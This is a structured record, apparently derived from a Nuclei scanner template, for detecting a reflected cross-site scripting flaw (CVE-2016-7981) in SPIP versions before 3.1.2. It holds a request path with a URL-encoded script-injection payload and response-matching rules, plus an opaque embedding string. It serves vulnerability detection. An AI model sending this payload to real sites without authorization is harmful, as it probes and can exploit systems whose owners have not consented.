# Slot: 1e8cdae8f47cdd5d
## Domain
security/nuclei/medium

## Invariant
SPIP <3.1.2 - Cross-Site Scripting

## Context
tags: cve2016, cve, xss, spip, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2016/CVE-2016-7981.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/ecrire/?exec=valider_xml&var_url=%22%3E%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['"></script><script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
6PAC8R36/Av7Bxj1DQ3/BfAhC/4QCQjc8Q0B4vvDCf0BBQcL/wD+Ew8A+//08QECCf8SAwEG/O4LBuv68wvHIQoP+/Hu/PwM+yIPEgLw/PP0Af8B/AT6FB0F/PMnBuT+G/X4f/gJ9vkR/OfcCwUFCSPe/NnyAgUCCv4S/QwNBh7/EAQD+QH7AQP9COsMDwX2AxnxFPX6/yXuB+oKDQX2Ggj09DMG0AUJBAD29gTg9/4OFQsTAfjsF/3w8f4AC+Hx8wYHCA4LB+olHvz85P0B+QQC+QAW++j77RcSDOYG8Yz7/AH8+wP6+wIYD/TY9wAZ3vkN9OzwAA/4JgkI9vgIFNsECQ4KBwby/fzoBvEA/BUDBAQAFgwH6goF/w/68+4LBwPkGPnyH/0R/RTuBf0LEfsEAQgP+QQV+u/n6PMOBpX8Cg70+Rja3hMDB/8E8REnAQv7/QM2CwD58BP/D/HzBg0BFP7uCgn1/e76BOkGAAzw9/rr9g8UE+7sCAT7CQ7v

## Metadata
- source: marked
- severity: medium
